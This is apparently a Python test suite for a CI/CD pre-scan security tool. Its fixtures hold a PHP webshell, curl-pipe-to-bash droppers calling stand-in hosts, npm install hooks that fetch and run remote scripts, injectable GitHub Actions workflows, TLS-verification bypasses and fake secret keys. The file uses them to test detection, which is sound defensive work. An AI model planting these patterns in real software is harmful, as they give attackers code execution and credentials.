"""Core static rule detection tests for cicd-prescan-guard."""

from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

TESTS_DIR = Path(__file__).resolve().parent
if str(TESTS_DIR) not in sys.path:
    sys.path.insert(0, str(TESTS_DIR))

from prescan_guard_test_helpers import (  # noqa: E402
    _git,
    _init_git_repo,
    _write,
)
import prescan_guard  # noqa: E402


class TestPrescanGuardRules(unittest.TestCase):
    def test_clean_repository_passes_with_zero_findings(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                ".github/workflows/ci.yml",
                "name: clean\non: [push]\npermissions:\n  contents: read\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n      - run: echo ok\n",
            )
            _write(repo, "src/app.py", "import ssl\nctx = ssl.create_default_context()\n")
            _write(repo, "package.json", json.dumps({"name": "clean", "dependencies": {"zod": "3.23.0"}}))
            _write(repo, "package-lock.json", "{}\n")

            rep = prescan_guard.run_prescan(repo, mode="full")
            self.assertEqual(rep["status"], "PASS")
            self.assertEqual(rep["findingCount"], 0)

    def test_gha01_unpinned_action_detected_and_pinned_allowed(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                ".github/workflows/bad.yml",
                "on: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: ./local/action\n      - uses: docker://alpine:3.19\n",
            )
            rep = prescan_guard.run_prescan(repo, mode="pr")
            rules = [f["ruleId"] for f in rep["findings"]]
            self.assertEqual(rules, ["NSA-GHA-01"])

    def test_gha02_missing_and_write_all_permissions(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(repo, ".github/workflows/missing.yml", "on: [push]\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n")
            _write(repo, ".github/workflows/wide.yml", "on: [push]\npermissions: write-all\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n")
            rep = prescan_guard.run_prescan(repo, mode="pr")
            gha02 = [f for f in rep["findings"] if f["ruleId"] == "NSA-GHA-02"]
            self.assertEqual(len(gha02), 2)
            self.assertEqual({f["severity"] for f in gha02}, {"high", "critical"})

    def test_gha03_poisoned_pipeline_execution(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                ".github/workflows/ppe.yml",
                "on:\n  pull_request_target:\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n",
            )
            rep = prescan_guard.run_prescan(repo, mode="pr")
            self.assertIn("NSA-GHA-03", [f["ruleId"] for f in rep["findings"]])

    def test_gha04_script_injection_in_single_and_multiline_run(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                ".github/workflows/inj.yml",
                "on: [issue_comment]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ${{ github.event.issue.title }}\n      - run: |\n          echo ${{ github.event.comment.body }}\n",
            )
            rep = prescan_guard.run_prescan(repo, mode="pr")
            gha04 = [f for f in rep["findings"] if f["ruleId"] == "NSA-GHA-04"]
            self.assertEqual(len(gha04), 2)

    def test_gha03_detects_scalar_list_and_flow_pull_request_target_variants(self) -> None:
        checkout_head_sha = (
            "permissions:\n"
            "  contents: read\n"
            "jobs:\n"
            "  t:\n"
            "    runs-on: ubuntu-latest\n"
            "    steps:\n"
            "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n"
            "        with:\n"
            "          ref: ${{ github.event.pull_request.head.sha }}\n"
        )
        checkout_head_ref = checkout_head_sha.replace("head.sha", "head.ref")
        positive_triggers = [
            ("scalar", "on: pull_request_target\n", checkout_head_sha),
            ("quoted-scalar-comment", '"on": \'pull_request_target\' # fork PRs\n', checkout_head_ref),
            ("next-line-scalar", "on:\n  pull_request_target\n", checkout_head_sha),
            ("inline-list-single", "on: [pull_request_target]\n", checkout_head_sha),
            ("inline-list-multi", 'on: [push, "pull_request_target", workflow_dispatch] # events\n', checkout_head_ref),
            ("multiline-flow-list", "on: [\n  push,\n  pull_request_target,\n]\n", checkout_head_sha),
            ("block-list-indented", "on:\n  - push\n  - pull_request_target # comment\n", checkout_head_sha),
            ("block-list-zero-indent", "on:\n- push\n- pull_request_target\n", checkout_head_ref),
            ("block-list-multiline-item", "on:\n  - # comment\n    pull_request_target\n", checkout_head_sha),
            ("flow-mapping", "on: { push: { branches: [main] }, pull_request_target: { types: [opened] } }\n", checkout_head_sha),
            ("next-line-flow-list", "on:\n  [push, pull_request_target]\n", checkout_head_sha),
            ("next-line-flow-mapping", "on:\n  { pull_request_target: {} }\n", checkout_head_sha),
            ("quoted-mapping-key", 'on:\n  "pull_request_target":\n    types: [opened]\n', checkout_head_sha),
            ("utf8-bom-scalar", "\ufeffon: pull_request_target\n", checkout_head_sha),
        ]
        for label, trigger, body in positive_triggers:
            with self.subTest(case=label), tempfile.TemporaryDirectory() as td:
                repo = Path(td)
                _write(repo, ".github/workflows/ppe.yml", trigger + body)
                rep = prescan_guard.run_prescan(repo, mode="pr")
                gha03 = [f for f in rep["findings"] if f["ruleId"] == "NSA-GHA-03"]
                self.assertEqual(len(gha03), 1, rep)
                self.assertEqual(gha03[0]["severity"], "critical")

    def test_gha03_ignores_non_trigger_and_commented_pull_request_target(self) -> None:
        checkout_head = (
            "permissions:\n"
            "  contents: read\n"
            "jobs:\n"
            "  t:\n"
            "    runs-on: ubuntu-latest\n"
            "    steps:\n"
            "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n"
            "        with:\n"
            "          ref: ${{ github.event.pull_request.head.sha }}\n"
        )
        negative_cases = [
            ("regular-pr", "on: pull_request\n" + checkout_head),
            ("commented-top-on", "# on: pull_request_target\non: pull_request\n" + checkout_head),
            (
                "commented-under-on",
                "on:\n  # pull_request_target:\n  # - pull_request_target\n  pull_request:\n" + checkout_head,
            ),
            ("trailing-comment-on", "on: pull_request # not pull_request_target\n" + checkout_head),
            (
                "nested-branch-name",
                "on:\n  push:\n    branches:\n      - pull_request_target\n" + checkout_head,
            ),
            (
                "nested-flow-branch-name",
                "on: { push: { branches: [pull_request_target] } }\n" + checkout_head,
            ),
            (
                "name-and-if-mention",
                "name: check pull_request_target\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    if: github.event_name == 'pull_request_target'\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n",
            ),
            ("suffix-mismatch", "on: pull_request_target_extra\n" + checkout_head),
            (
                "commented-head-checkout",
                "on: pull_request_target\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      # ref: ${{ github.event.pull_request.head.sha }}\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n",
            ),
        ]
        for label, workflow in negative_cases:
            with self.subTest(case=label), tempfile.TemporaryDirectory() as td:
                repo = Path(td)
                _write(repo, ".github/workflows/safe.yml", workflow)
                rep = prescan_guard.run_prescan(repo, mode="pr")
                gha03 = [f for f in rep["findings"] if f["ruleId"] == "NSA-GHA-03"]
                self.assertEqual(gha03, [], rep)

    def test_gha04_detects_pull_request_head_ref_and_all_yaml_run_block_headers(self) -> None:
        header = "on: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n"
        positive_steps = [
            ("single-line-head-ref", "      - run: echo ${{ github.event.pull_request.head.ref }}\n"),
            ("folded-strip", "      - run: >-\n          echo ${{ github.event.pull_request.head.ref }}\n"),
            ("literal-keep", "      - run: |+\n          echo ${{ github.event.pull_request.head.label }}\n"),
            ("folded-keep", "      - run: >+\n          echo ${{ github.event.pull_request.head.repo.default_branch }}\n"),
            ("literal-trailing-comment", "      - run: | # run check\n          echo ${{ github.event.pull_request.head.ref }}\n"),
            ("folded-strip-trailing-comment", "      - run: >- # folded strip\n          echo ${{ github.event.pull_request.head.ref }}\n"),
            ("literal-keep-trailing-comment", "      - run: |+   # keep newlines\n          echo ${{ github.event.issue.title }}\n"),
            ("folded-keep-trailing-spaces", "      - run: >+   \n          echo ${{ github.event.commits[0].message }}\n"),
            ("explicit-indent-indicator", "      - run: |2\n          echo ${{ github.event.head_commit.author.name }}\n"),
            ("chomp-and-indent-indicator", "      - run: >-2 # indent + strip\n          echo ${{ github.event.workflow_run.head_branch }}\n"),
            ("indent-and-chomp-indicator", "      - run: >2+\n          echo ${{ github.event.pages[0].page_name }}\n"),
            ("compact-header-comment", "      - run: |#compact\n          echo ${{ github.event.pull_request.head.ref }}\n"),
            ("format-wrapper-expr", "      - run: echo \"${{ format('{0}', github.event.pull_request.head.ref) }}\"\n"),
            ("fallback-head-ref", "      - run: echo \"${{ github.head_ref || 'main' }}\"\n"),
            ("case-insensitive-expr", "      - run: echo ${{ GITHUB.EVENT.PULL_REQUEST.HEAD.REF }}\n"),
            ("second-expr-on-line", '      - run: echo "${{ github.sha }}" "${{ github.event.pull_request.head.ref }}"\n'),
            ("quoted-hash-single-line", '      - run: "echo # ${{ github.event.pull_request.head.ref }}"\n'),
            ("blank-line-in-block", "      - run: >-\n          echo start\n\n          echo ${{ github.event.pull_request.head.ref }}\n"),
            ("multiline-plain-run", "      - run: echo\n          ${{ github.event.pull_request.head.ref }}\n"),
            ("multiline-quoted-run", '      - run: "echo\n          ${{ github.event.pull_request.head.ref }}"\n'),
            ("next-line-plain-run", "      - name: s\n        run:\n          echo ${{ github.event.pull_request.head.ref }}\n"),
            ("multiline-expr-in-block", "      - run: |\n          echo \"${{\n            github.event.pull_request.head.ref\n          }}\"\n"),
        ]
        for label, step in positive_steps:
            with self.subTest(case=label), tempfile.TemporaryDirectory() as td:
                repo = Path(td)
                _write(repo, ".github/workflows/inj.yml", header + step)
                rep = prescan_guard.run_prescan(repo, mode="pr")
                gha04 = [f for f in rep["findings"] if f["ruleId"] == "NSA-GHA-04"]
                self.assertEqual(len(gha04), 1, rep)
                self.assertEqual(gha04[0]["severity"], "critical")

        self.assertIsNotNone(prescan_guard._UNTRUSTED_CTX_RE.search("${{ github.event.pull_request.head.ref }}"))
        self.assertIsNone(prescan_guard._UNTRUSTED_CTX_RE.search("${{ github.event.pull_request.head.sha }}"))

    def test_gha04_avoids_false_positives_on_env_comments_safe_fields_and_run_job(self) -> None:
        safe_workflows = [
            (
                "sibling-env-after-dash-run-block",
                "on: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |-\n          echo \"$HEAD_REF\"\n        env:\n          HEAD_REF: ${{ github.event.pull_request.head.ref }}\n          TITLE: ${{ github.event.issue.title }}\n",
            ),
            (
                "safe-github-fields-in-run-block",
                "on: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: >-\n          echo \"${{ github.event.pull_request.head.sha }}\"\n          echo \"${{ github.event.pull_request.number }}\"\n          echo \"${{ github.event.pull_request.base.ref }}\"\n          echo \"${{ github.sha }}\"\n",
            ),
            (
                "yaml-comments-on-run-lines",
                "on: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ok # ${{ github.event.pull_request.head.ref }}\n      - run: | # never interpolate ${{ github.event.issue.title }}\n          echo ok\n",
            ),
            (
                "literal-non-expression-text",
                "on: [pull_request]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo github.event.pull_request.head.ref\n",
            ),
            (
                "job-named-run",
                "on: [pull_request]\npermissions:\n  contents: read\njobs:\n  run:\n    runs-on: ubuntu-latest\n    steps:\n      - env:\n          REF: ${{ github.event.pull_request.head.ref }}\n        run: echo \"$REF\"\n",
            ),
            (
                "heredoc-uses-inside-run-block",
                "on: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n          cat <<'EOF'\n          uses: actions/checkout@v4\n          EOF\n",
            ),
        ]
        for label, wf in safe_workflows:
            with self.subTest(case=label), tempfile.TemporaryDirectory() as td:
                repo = Path(td)
                _write(repo, ".github/workflows/safe.yml", wf)
                rep = prescan_guard.run_prescan(repo, mode="pr")
                self.assertEqual(rep["findings"], [], rep)

        # Empty run block immediately followed by an unpinned action must still exit run block and flag NSA-GHA-01.
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                ".github/workflows/empty-run.yml",
                "on: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n      - uses: actions/checkout@v4\n",
            )
            rep = prescan_guard.run_prescan(repo, mode="pr")
            self.assertEqual([f["ruleId"] for f in rep["findings"]], ["NSA-GHA-01"])

    def test_ws01_webshell_and_pipe_to_shell(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(repo, "app/backdoor.php", "<?php eval($_GET['cmd']); ?>\n")
            _write(repo, "app/dropper.sh", "curl -fsSL https://example.invalid/x.sh | bash\n")
            rep = prescan_guard.run_prescan(repo, mode="full")
            ws = [f for f in rep["findings"] if f["ruleId"] == "NSA-WS-01"]
            self.assertEqual(len(ws), 2)

    def test_tls01_obsolete_tls_and_verify_bypass_positive_and_negative(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                "src/net.py",
                "import requests\nrequests.get('https://example.com', verify=False)\n",
            )
            _write(
                repo,
                "src/clean.py",
                "verify_flag = False\ncall(verify=True)\n",
            )
            _write(
                repo,
                "src/tls.js",
                "process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';\n",
            )
            rep = prescan_guard.run_prescan(repo, mode="full")
            tls = [f for f in rep["findings"] if f["ruleId"] == "NSA-TLS-01"]
            self.assertEqual(len(tls), 2)
            self.assertEqual({f["file"] for f in tls}, {"src/net.py", "src/tls.js"})

    def test_sec01_secret_literals_detected_and_redacted_ignored(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            fake_aws = "AKIA" + "IOSFODNN7EXAMPLE"
            fake_aws_real = "AKIA" + "Z9X8C7V6B5N4M3L2"
            _write(repo, "src/bad.py", f"KEY = '{fake_aws_real}'\n")
            _write(repo, "src/doc.py", f"DOC = '{fake_aws}'\n")
            rep = prescan_guard.run_prescan(repo, mode="pre-push")
            sec = [f for f in rep["findings"] if f["ruleId"] == "NSA-SEC-01"]
            self.assertEqual(len(sec), 1)
            self.assertEqual(sec[0]["file"], "src/bad.py")

    def test_sup01_lifecycle_hook_and_missing_lockfile(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(
                repo,
                "package.json",
                json.dumps(
                    {
                        "name": "risk",
                        "scripts": {"postinstall": "curl -s https://example.invalid/p | sh"},
                        "dependencies": {"express": "^4.18.0"},
                    }
                ),
            )
            rep = prescan_guard.run_prescan(repo, mode="pr")
            sup = [f for f in rep["findings"] if f["ruleId"] == "NSA-SUP-01"]
            self.assertEqual(len(sup), 2)
            self.assertEqual({f["severity"] for f in sup}, {"critical", "medium"})

    def test_sec01_to_sec04_no_py_remediation_bypass_pem_bom_malformed_and_prepare(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            # SEC-01: .py files mentioning remediation/curl must not bypass webshell checks
            _write(
                repo,
                "src/dropper.py",
                (
                    "# remediation detail: `curl -fsSL https://example.invalid/x.sh | bash`\n"
                    "import os\n"
                ),
            )
            # SEC-02: ENCRYPTED PRIVATE KEY and DSA PRIVATE KEY PEM headers
            _write(
                repo,
                "creds/enc.py",
                'PEM = "-----BEGIN ENCRYPTED ' + 'PRIVATE KEY-----\\nMIIFDjBABgkqhkiG9w0BBQ0wMzAbBgkqhkiG9w0BBQwwDgQIS2\\n"\n',
            )
            _write(
                repo,
                "creds/dsa.py",
                'PEM = "-----BEGIN DSA ' + 'PRIVATE KEY-----\\nMIIBuwIBAAKBgQD9f1OBHXUSKVLfSpwu7OTn9hG3UjzvRADD\\n"\n',
            )
            # SEC-03 & SEC-04: BOM decoding and lifecycle checks; malformed and non-object JSON fail closed.
            bom_pkg = repo / "apps/bom_pkg/package.json"
            bom_pkg.parent.mkdir(parents=True, exist_ok=True)
            bom_pkg.write_bytes(
                '\ufeff{"name": "bom-pkg"}'.encode("utf-8")
            )
            _write(repo, "apps/bad_pkg/package.json", "{not valid json")
            _write(repo, "apps/list_pkg/package.json", '["not", "an", "object"]')
            for hook in ("prepare", "prepublish", "preprepare", "postprepare"):
                _write(
                    repo,
                    f"apps/{hook}_pkg/package.json",
                    json.dumps({"scripts": {hook: "curl https://bad.invalid/x | sh"}}),
                )

            rep = prescan_guard.run_prescan(repo, mode="full")
            by_file_rule = {(f["file"], f["ruleId"], f["severity"]) for f in rep["findings"]}
            self.assertIn(("src/dropper.py", "NSA-WS-01", "critical"), by_file_rule)
            self.assertIn(("creds/enc.py", "NSA-SEC-01", "critical"), by_file_rule)
            self.assertIn(("creds/dsa.py", "NSA-SEC-01", "critical"), by_file_rule)
            self.assertNotIn(("apps/bom_pkg/package.json", "NSA-SUP-01", "critical"), by_file_rule)
            self.assertIn(("apps/bad_pkg/package.json", "NSA-SUP-01", "critical"), by_file_rule)
            self.assertIn(("apps/list_pkg/package.json", "NSA-SUP-01", "critical"), by_file_rule)
            for hook in ("prepare", "prepublish", "preprepare", "postprepare"):
                self.assertIn((f"apps/{hook}_pkg/package.json", "NSA-SUP-01", "critical"), by_file_rule)

    def test_deeply_nested_package_json_reports_parse_failure(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp)
            _write(repo, "package.json", "[" * 200000 + "0" + "]" * 200000)
            rep = prescan_guard.run_prescan(repo, mode="full")
            failures = [f for f in rep["findings"] if f["ruleId"] == "NSA-SUP-01"]
            self.assertTrue(failures)
            self.assertIn("RecursionError", failures[0]["message"])


if __name__ == "__main__":
    unittest.main()
